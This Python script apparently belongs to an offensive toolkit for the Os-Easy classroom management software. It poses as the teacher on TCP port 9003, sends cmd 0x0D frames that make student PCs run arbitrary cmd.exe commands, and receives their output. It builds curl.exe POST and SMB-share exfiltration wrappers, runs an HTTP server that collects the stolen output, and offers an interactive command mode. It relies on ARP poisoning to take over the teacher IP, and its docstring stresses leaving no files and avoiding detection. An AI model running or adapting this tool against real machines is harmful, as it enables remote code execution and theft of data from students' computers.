#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""zero_file_cmd_9003.py - drop-free remote command channel over Os-Easy 9003 (py3.8, stdlib).

Plan A ("zero file"): instead of dropping kill3.bat + PowerShell downloader through
MMPC 9030, act as the teacher on TCP 9003 and send cmd 0x0D frames.  StudentLogic
dispatches 0x0D straight to Student.exe -> systemoper.dll:

    SYS_RunCommand(Para, Tag)  = cmd.exe /k <Para>      when Path contains "cmd.exe"
    SYS_RunProcess(Path,Para)  = ShellExecuteW(...)     otherwise

Nothing is written to disk by this tool, no script interpreter is started, no download
happens; only the already-signed cmd.exe runs.  Command output is returned through a
channel that is normally not flagged:

  --exfil http   <cmd> 2>&1 | curl.exe -s -X POST --data-binary @- http://<host>:<port>/out
  --exfil smb    <cmd> > \\\\<host>\\<share>\\oe_out.txt 2>&1
  --exfil none   no output capture (fire-and-forget)

Note: cmd 0x0D carries the payload as raw UTF-8 JSON {"Path":...,"Para":...,"Tag":...}
(see reports/remotecommand/00_OVERVIEW.md); f3 is set to the payload length, matching
every ASCII-JSON frame in the capture (cmd 45/111/116).

Prerequisite: the student must actually connect to us as its teacher.  In a classroom
that means occupying the configured teacher IP (core.conf / login-selected IP), e.g.
with tools/arp_teacher_poison.py or an IP alias.  7777 broadcast does NOT set the
connection target (see reports/channelscan/01_FULL_REVERSE.md).

Examples
  python zero_file_cmd_9003.py --listen 0.0.0.0:9003 --handshake \
      --cmd "whoami /priv" --cmd "hostname" \
      --exfil http --http-url-host 192.168.1.50 --http-bind 0.0.0.0:8080
  python zero_file_cmd_9003.py --listen 0.0.0.0:9003 --interactive --exfil smb \
      --smb-share '\\\\192.168.1.50\\share'
  python zero_file_cmd_9003.py --selftest

Safety: emits protocol frames and (optionally) receives HTTP POSTs.  Use only on
equipment you are authorised to test.
"""

import argparse
import json
import os
import socket
import subprocess
import sys
import threading
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fake_teacher_9003 import build_frame, parse_frames, cmd_name, preview, policy_payload  # noqa: E402

DEFAULT_PORT = 9003
CMD_REMOTE = 0x0D


# ---------------------------------------------------------------------------
# frame construction (cmd 0x0D)
# ---------------------------------------------------------------------------
def remote_cmd_payload(para, tag=0, path="cmd.exe"):
    """Raw JSON exactly as Student.exe!FUN_00493a80 parses it."""
    obj = {"Path": path, "Para": para, "Tag": tag}
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode("utf-8")


def remote_cmd_frame(para, tag=0, path="cmd.exe", f3_mode="len"):
    payload = remote_cmd_payload(para, tag=tag, path=path)
    f3 = len(payload) if f3_mode == "len" else 0
    return build_frame(CMD_REMOTE, 0, 0, f3, payload)


# ---------------------------------------------------------------------------
# command wrapping + exfiltration
# ---------------------------------------------------------------------------
def wrap_command(cmd, exfil="http", target_os="windows", http_url=None,
                 smb_share=None, curl_timeout=20):
    """Return the Para string that cmd.exe / shell will execute.

    The output is piped to a signed, already-present binary (curl.exe on Win10 1803+,
    /usr/bin/curl on Linux test beds) or redirected to an SMB share.  No PowerShell.
    """
    cmd = cmd.strip()
    if not cmd:
        raise ValueError("empty command")
    if exfil == "none":
        return (cmd + " & exit") if target_os == "windows" else cmd
    if exfil == "http":
        if not http_url:
            raise ValueError("http exfil needs --http-url")
        if target_os == "windows":
            return ('%s 2>&1 | curl.exe -s --max-time %d -H "Content-Type: text/plain" '
                    '-X POST --data-binary @- "%s" & exit' % (cmd, curl_timeout, http_url))
        return ('%s 2>&1 | curl -s --max-time %d -H "Content-Type: text/plain" '
                '-X POST --data-binary @- "%s"' % (cmd, curl_timeout, http_url))
    if exfil == "smb":
        if not smb_share:
            raise ValueError("smb exfil needs --smb-share")
        if target_os != "windows":
            raise ValueError("smb exfil is only meaningful on a Windows target")
        dst = smb_share.rstrip("\\") + "\\oe_out.txt"
        return '%s > "%s" 2>&1 & exit' % (cmd, dst)
    raise ValueError("unknown exfil mode %r" % (exfil,))


# ---------------------------------------------------------------------------
# HTTP receiver for exfiltrated command output
# ---------------------------------------------------------------------------
class ExfilHandler(BaseHTTPRequestHandler):
    server_version = "oe-exfil/1.0"

    def log_message(self, fmt, *a):  # keep the console clean
        pass

    def _store(self, body):
        srv = self.server
        rec = {"time": time.strftime("%Y-%m-%d %H:%M:%S"),
               "peer": "%s:%d" % self.client_address,
               "path": self.path,
               "len": len(body),
               "body": body.decode("utf-8", "replace")}
        with srv.lock:
            srv.records.append(rec)
            if srv.recv_path:
                with open(srv.recv_path, "a", encoding="utf-8") as f:
                    f.write(json.dumps(rec, ensure_ascii=False) + "\n")
        text = rec["body"].replace("\r", " ").replace("\n", " | ")
        print("[exfil] %s %s bytes=%d  %s" % (rec["peer"], self.path, len(body), text[:300]))

    def do_POST(self):  # noqa: N802
        try:
            n = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            n = 0
        body = self.rfile.read(n) if n > 0 else b""
        self._store(body)
        self.send_response(200)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")

    def do_GET(self):  # noqa: N802
        self.send_response(200)
        self.send_header("Content-Length", "2")
        self.end_headers()
        self.wfile.write(b"ok")


class ExfilServer(object):
    def __init__(self, bind="0.0.0.0", port=8080, recv_path=None):
        self.httpd = ThreadingHTTPServer((bind, port), ExfilHandler)
        self.httpd.records = []
        self.httpd.recv_path = recv_path
        self.httpd.lock = threading.Lock()
        self.thread = threading.Thread(target=self.httpd.serve_forever, name="exfil", daemon=True)

    def start(self):
        self.thread.start()
        return self.httpd.server_address[1]

    def stop(self):
        try:
            self.httpd.shutdown()
            self.httpd.server_close()
        except Exception:
            pass

    @property
    def records(self):
        return self.httpd.records


# ---------------------------------------------------------------------------
# fake-teacher 9003 server
# ---------------------------------------------------------------------------
class ZeroFileTeacher(object):
    def __init__(self, args):
        self.args = args
        self.stop_evt = threading.Event()
        self.sent = []
        self.received = []
        self.lock = threading.Lock()

    # --- logging -----------------------------------------------------------
    def log(self, msg):
        print("[zero9003] " + msg)

    # --- incoming student frames ------------------------------------------
    def reader(self, conn, peer):
        buf = b""
        conn.settimeout(0.5)
        while not self.stop_evt.is_set():
            try:
                chunk = conn.recv(65536)
            except socket.timeout:
                continue
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
            frames, buf = parse_frames(buf)
            for cmd, f1, f2, f3, payload in frames:
                with self.lock:
                    self.received.append({"cmd": cmd, "f1": f1, "f2": f2,
                                          "f3": f3, "len": len(payload)})
                self.log("<< %s cmd=%d(0x%x) f1=%d f2=%d f3=%d len=%d %s"
                         % (peer, cmd, cmd, f1, f2, f3, len(payload), preview(payload, 60)))

    # --- handshake ---------------------------------------------------------
    def handshake_frames(self):
        a = self.args
        name = a.student_name
        frames = [build_frame(0x18, 0, 0, 0,
                              '{\n   "enable" : 1\n}\n'.encode("utf-16-le"))]
        p116 = ('{\n   "curflowernum" : 0,\n   "ip" : "%s",\n   "name" : "%s",\n'
                '   "totalflowernum" : 0\n}\n' % (a.student_ip, name)).encode("utf-8")
        frames.append(build_frame(0x74, 0, 0, len(p116), p116))
        frames.append(build_frame(0x0B, 1, 0, 0,
                                  ('/1/0/0///0/0/1/%s/1244/' % name).encode("utf-16-le")))
        p111 = ('{\n   "autosign" : true,\n   "ip" : "%s",\n   "mac" : "",\n'
                '   "name" : "",\n   "pcname" : "",\n   "shownum" : true,\n'
                '   "stunum" : ""\n}\n' % a.student_ip).encode("utf-8")
        frames.append(build_frame(0x6F, 0, 0, len(p111), p111))
        frames.append(build_frame(0x1C, 0, 0, 0,
                                  '{\n   "LimitFileSize" : 0\n}\n'.encode("utf-16-le")))
        p45 = ('{\n   "assist_ip" : "%s",\n   "controller_port" : %d,\n'
               '   "fileTransferPort" : 8555,\n   "general_education" : 0,\n'
               '   "home_work_server_ip" : "0.0.0.0",\n   "ioControlLevel" : 0,\n'
               '   "local_time" : "/2026/9/22/2/16/54/24/849/",\n'
               '   "lockedAfterNetBroken" : 0,\n   "screenUdpVerityPort" : 7788,\n'
               '   "transferType" : "multicast",\n   "waitseconds" : 80\n}\n'
               % (a.teacher_ip, a.controller_port)).encode("utf-8")
        frames.append(build_frame(0x2D, 0, 0, len(p45), p45))
        if a.policy != "none":
            # clear = 0xBC000000, i.e. "no restriction"; keeps parity with the captured
            # teacher stream (cmd 500) without imposing any control on the student.
            if a.policy == "clear":
                pol = policy_payload(ctrlcode=0xBC000000, server_ip=a.teacher_ip)
            else:
                pol = policy_payload(server_ip=a.teacher_ip)
            frames.append(build_frame(0x1F4, 0, 0, len(pol) - 1, pol))
        return frames

    # --- command dispatch --------------------------------------------------
    def send_command(self, conn, cmd_text, idx):
        para = wrap_command(cmd_text,
                            exfil=self.args.exfil,
                            target_os=self.args.target_os,
                            http_url=self.args.http_url,
                            smb_share=self.args.smb_share,
                            curl_timeout=self.args.curl_timeout)
        tag = idx
        wire = remote_cmd_frame(para, tag=tag, f3_mode=self.args.f3_mode)
        conn.sendall(wire)
        with self.lock:
            self.sent.append({"tag": tag, "cmd": cmd_text, "para": para,
                              "wire_len": len(wire)})
        self.log(">> cmd 0x0d tag=%d %r -> %r" % (tag, cmd_text, para))

    def handle(self, conn, peer):
        self.log("student connected from %s" % peer)
        rt = threading.Thread(target=self.reader, args=(conn, peer), name="reader", daemon=True)
        rt.start()
        try:
            if self.args.handshake:
                for wire in self.handshake_frames():
                    conn.sendall(wire)
                    time.sleep(self.args.frame_gap)
                self.log("handshake sent (%d frames)" % (6 + (1 if self.args.policy != "none" else 0)))
            idx = 0
            for text in self.args.cmds:
                self.send_command(conn, text, idx)
                idx += 1
                time.sleep(self.args.frame_gap)
            if self.args.interactive:
                self.log("interactive mode: type a command per line (blank line / EOF ends)")
                while not self.stop_evt.is_set():
                    try:
                        line = input("cmd> ")
                    except (EOFError, KeyboardInterrupt):
                        break
                    if not line.strip():
                        break
                    self.send_command(conn, line, idx)
                    idx += 1
            # keep the connection open so output can be POSTed back
            end = time.time() + self.args.linger
            while time.time() < end and not self.stop_evt.is_set():
                time.sleep(0.1)
        except OSError as exc:
            self.log("connection error: %s" % exc)
        finally:
            try:
                conn.close()
            except OSError:
                pass
            self.stop_evt.set()
            self.log("student session closed (sent=%d received=%d)"
                     % (len(self.sent), len(self.received)))

    # --- accept loop -------------------------------------------------------
    def serve(self):
        host, port = self.args.listen.rsplit(":", 1)
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((host, int(port)))
        srv.listen(5)
        srv.settimeout(1.0)
        self.log("listening on %s:%s (exfil=%s, target_os=%s)"
                 % (host, port, self.args.exfil, self.args.target_os))
        deadline = time.time() + self.args.wait if self.args.wait > 0 else None
        while not self.stop_evt.is_set():
            if deadline and not self.received and not self.sent and time.time() > deadline:
                self.log("no student connected within %.0fs" % self.args.wait)
                break
            try:
                conn, addr = srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=self.handle, args=(conn, "%s:%d" % addr),
                             name="session", daemon=True).start()
            if self.args.once:
                # wait for the session thread to finish
                while not self.stop_evt.is_set():
                    time.sleep(0.2)
                break
        try:
            srv.close()
        except OSError:
            pass
        self.log("teacher stopped (sent=%d received=%d)"
                 % (len(self.sent), len(self.received)))

    # --- result export -----------------------------------------------------
    def write_results(self, outdir):
        if not outdir:
            return
        os.makedirs(outdir, exist_ok=True)
        path = os.path.join(outdir, "teacher.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"listen": self.args.listen, "exfil": self.args.exfil,
                       "target_os": self.args.target_os,
                       "sent": self.sent, "received": self.received},
                      f, indent=2, ensure_ascii=False)
        self.log("results written to %s" % path)


# ---------------------------------------------------------------------------
# selftest
# ---------------------------------------------------------------------------
def selftest():
    ok = []

    pay = remote_cmd_payload("whoami", tag=7)
    obj = json.loads(pay.decode("utf-8"))
    assert obj["Path"] == "cmd.exe" and obj["Para"] == "whoami" and obj["Tag"] == 7
    ok.append("payload json")

    wire = remote_cmd_frame("hostname", tag=3)
    frames, rest = parse_frames(bytearray(wire))
    assert not rest and len(frames) == 1
    cmd, f1, f2, f3, body = frames[0]
    assert cmd == 0x0D and f1 == 0 and f2 == 0 and f3 == len(body)
    assert json.loads(body.decode("utf-8"))["Para"] == "hostname"
    ok.append("0x0d frame roundtrip")

    w = wrap_command("whoami", "http", "windows", http_url="http://1.2.3.4:9/out")
    assert "curl.exe" in w and "cmd.exe" not in w and "& exit" in w and "@-" in w
    ok.append("windows http wrapper")

    w = wrap_command("dir", "smb", "windows", smb_share="\\\\10.0.0.5\\share")
    assert r"\\10.0.0.5\share\oe_out.txt" in w and "2>&1" in w
    ok.append("windows smb wrapper")

    w = wrap_command("id -u", "http", "posix", http_url="http://1.2.3.4:9/out")
    assert "| curl " in w and "& exit" not in w
    ok.append("posix http wrapper")

    w = wrap_command("whoami", "none", "windows")
    assert w == "whoami & exit"
    ok.append("none wrapper")

    srv = ExfilServer(bind="127.0.0.1", port=0)
    port = srv.start()
    req = urllib.request.Request("http://127.0.0.1:%d/out?id=3" % port,
                                 data=b"nt authority\\system\n",
                                 headers={"Content-Type": "text/plain"}, method="POST")
    urllib.request.urlopen(req, timeout=5).read()
    for _ in range(50):
        if srv.records:
            break
        time.sleep(0.05)
    assert srv.records and srv.records[0]["body"].startswith("nt authority")
    srv.stop()
    ok.append("http exfil roundtrip")

    print("zero-file selftest OK: %s" % ", ".join(ok))


# ---------------------------------------------------------------------------
# main
# ---------------------------------------------------------------------------
def build_parser():
    p = argparse.ArgumentParser(
        description="drop-free Os-Easy 9003 remote command channel (cmd 0x0D)")
    p.add_argument("--listen", default="0.0.0.0:%d" % DEFAULT_PORT,
                   help="fake teacher listen address (host:port)")
    p.add_argument("--handshake", action="store_true", default=True,
                   help="send the observed teacher handshake before commands (default on)")
    p.add_argument("--no-handshake", dest="handshake", action="store_false")
    p.add_argument("--student-name", default="student")
    p.add_argument("--student-ip", default="192.168.1.57")
    p.add_argument("--teacher-ip", default="192.168.1.200",
                   help="assist_ip advertised in the cmd 0x2d config frame")
    p.add_argument("--controller-port", type=int, default=8040)
    p.add_argument("--policy", choices=["none", "clear", "default"], default="none",
                   help="also send a cmd 500 policy frame (clear=0xBC000000, default=blocked-page tip)")
    p.add_argument("--cmd", action="append", default=[], dest="cmd_list",
                   help="command to run on the student (repeatable)")
    p.add_argument("--interactive", action="store_true",
                   help="send further commands from stdin after the preset list")
    p.add_argument("--exfil", choices=["http", "smb", "none"], default="http")
    p.add_argument("--http-bind", default="0.0.0.0:8080",
                   help="local receiver address for exfil (host:port)")
    p.add_argument("--http-url-host", default=None,
                   help="host/IP the student should POST to (default: --http-bind host)")
    p.add_argument("--http-url", default=None,
                   help="override the complete exfil URL")
    p.add_argument("--smb-share", default=None,
                   help=r"UNC share for smb exfil, e.g. \\192.168.1.50\share")
    p.add_argument("--curl-timeout", type=int, default=20)
    p.add_argument("--target-os", choices=["windows", "posix"], default="windows",
                   help="wrapper flavour for the student shell (posix is for lab tests)")
    p.add_argument("--f3-mode", choices=["len", "zero"], default="len",
                   help="cmd 0x0d f3 field: payload length (default) or zero")
    p.add_argument("--frame-gap", type=float, default=0.15,
                   help="delay between frames in seconds")
    p.add_argument("--linger", type=float, default=5.0,
                   help="keep the session open after the last command (exfil window)")
    p.add_argument("--wait", type=float, default=120.0,
                   help="seconds to wait for the student to connect (0 = forever)")
    p.add_argument("--once", action="store_true", default=True,
                   help="serve one student then stop (default)")
    p.add_argument("--no-once", dest="once", action="store_false")
    p.add_argument("--out", default="zero_file_out", help="directory for teacher.json/recv")
    p.add_argument("--selftest", action="store_true")
    return p


def resolve_urls(args):
    if args.exfil == "http":
        if not args.http_url:
            host, port = args.http_bind.rsplit(":", 1)
            pub = args.http_url_host or host
            args.http_url = "http://%s:%s/out" % (pub, port)
        if args.http_url_host and args.http_url.endswith("/out"):
            pass
    if args.out:
        os.makedirs(args.out, exist_ok=True)


def main(argv=None):
    args = build_parser().parse_args(argv)
    if hasattr(sys.stdout, "reconfigure"):
        try:
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass
    if args.selftest:
        selftest()
        return 0

    args.cmds = args.cmd_list
    resolve_urls(args)

    exfil_srv = None
    if args.exfil == "http":
        host, port = args.http_bind.rsplit(":", 1)
        recv_path = os.path.join(args.out, "recv.jsonl") if args.out else None
        exfil_srv = ExfilServer(bind=host, port=int(port), recv_path=recv_path)
        real_port = exfil_srv.start()
        if str(real_port) != port and args.http_url_host is None:
            args.http_url = args.http_url.replace(":%s/" % port, ":%d/" % real_port, 1)
        print("[zero9003] exfil HTTP listening on %s:%d, student posts to %s"
              % (host, real_port, args.http_url))

    teacher = ZeroFileTeacher(args)
    try:
        teacher.serve()
    finally:
        if exfil_srv:
            time.sleep(0.3)
            exfil_srv.stop()
        teacher.write_results(args.out)
    return 0


if __name__ == "__main__":
    sys.exit(main())